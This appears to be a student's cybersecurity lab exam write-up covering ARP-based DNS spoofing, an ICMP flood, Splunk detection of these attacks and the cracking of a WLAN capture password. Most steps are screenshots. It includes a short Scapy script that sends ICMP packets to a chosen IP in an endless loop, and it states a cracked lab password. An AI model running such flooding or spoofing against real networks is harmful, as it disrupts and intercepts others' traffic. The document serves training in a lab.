# Implementation of Arpspoof tool and Splunk SIEM Tool with cracking password
## Use the arpspoof tool to perform the following attacks [10 Marks]
### a. Use ARP packets to perform the DNS spoofing attack. Whatever the website the user types, it should navigate to http://testphp.vulnweb.com/login.php as a part of the attack.

```victim```
ww
![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/91fb2483-8c1e-4a67-a95f-15040231d430)

Kali default gateway

Arp Spoof Started

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/afa514e2-55c6-4d97-830b-00b24d11dd74)

```arp -a```

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/60f48dbb-74b5-4506-8700-20a0da8810f7)

```spoofhost.txt```

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/5b88fc3d-f8a6-4b2b-9d6a-360b633f6147)

Dns Spoof Host

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/9f565039-b3a8-4e71-84fb-8b55bc4e5aac)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/1f524bb6-e4a9-489f-aaf7-4fe91c0cfe50)


### b. Use ICMP Packets to perform only DDOS attacks over the victim.

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/2841ce9f-f3b8-4a91-a163-f31e863d5abf)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/4b3c1ac8-48dd-44e5-a5e2-9eba06cdb97d)

```
from scapy.all import *

# Function to send ICMP packets
def send_icmp_packet(dst_ip):
    icmp_packet = IP(dst=dst_ip)/ICMP()
    send(icmp_packet, loop=True, verbose=False)

# Main function
def main():
    target_ip = input("Enter the target IP address: ")
    while True:
        send_icmp_packet(target_ip)

if __name__ == "__main__":
    main()
```

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/62d4e097-6b63-4526-933d-4b1b3eb8323c)

DDOS Attack is performed

## 2. Use Splunk to answer the following questions:
### a. Capture these above attacks using Splunk in an active or passive method. (10 Marks)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/a11334b3-482f-42ee-8465-92f17cde4169)

### b. Identify and Analyse the Indicator of Compromise for the attack. (5 Marks)

-An Indicator of Compromise (IoC) is any piece of evidence or anomaly that suggests a network intrusion or security breach has occurred. IoCs can take various forms, including:

* File Hashes: Hash values of known malicious files or executables found on systems.
* IP Addresses: IP addresses associated with malicious activity, such as command and control servers or sources of malicious traffic.
* Domain Names: Domain names linked to malicious activities, phishing campaigns, or hosting malicious content.
* URLs: URLs used in phishing emails or websites hosting exploit kits or malware payloads.
* File Paths: Unusual file paths or directories commonly used by malware for persistence or data exfiltration.
* Network Traffic Patterns: Anomalous network traffic, such as unusual spikes in DNS queries, connections to known malicious IP addresses, or unexpected outbound traffic.
* System Logs: Suspicious entries in system logs, including failed login attempts, privilege escalations, or unusual system activities.

-For DNS Spoofing Attack IOC can be :

* DNS Log Analysis and DNS Traffic Analysis
* File Hash, Suspicious IP Address and anamoulous Login Activity

### c. Explore and create an Alert for similar attacks in the Future. (5 Marks)

-We should create an alert to monitor such type of events when encountered in future.


* first selecting due to which incident the attack is generated
* Select Monitoring tool
* Create alerts.
* Test the alerts
* Fine- Tuning the alert
* Document the alert rules which are craftes
* Continuous Improvement.

## 3. Use the given PCAP file to analyse and answer the following questions:

### a. Decrypt the traffic by cracking the password using appropriate tools and techniques. It is a must to mention briefly your method of cracking the password in the documentation. [HINT: password length – 16, Capital letter – 2, numerals – 6, It is a repetition of the same word as [CyberCyber].[6 Marks]

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/4890a082-f57e-4a6a-9c24-931b1551edee)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/59aa869f-bcd8-42d0-b45a-5a3ce3280983)

Change the .cap file to .pcap file to run in wireshark
![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/75af5521-0aca-415f-a007-5685077fdfed)

-Password cracked ```Cisco123Cisco123```

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/d3a93441-2716-49bb-8406-6d7868fe2c73)

## (b) Analyse the decrypted traffic using tools to identify the malicious/suspicious activity recorded in the WLAN. [4 Marks]

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/24b8161a-4076-4dae-b5bd-ed12b3154b3b)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/aff772f9-f540-4d0d-85df-0f1827e605a6)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/612fcac2-727b-469b-930c-e82696db7dde)

-On Analyzing the pcap file, we can observe that Voip call is made through Skinny Protocol and all details regarding the call are available in this pcap.

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/7fab5fcf-f814-451e-bb3f-3cc1598cb141)

![image](https://github.com/ddeepika42/CYBERLAB_QP/assets/59677495/80af53d5-8159-4009-becf-7e07936ecd24)





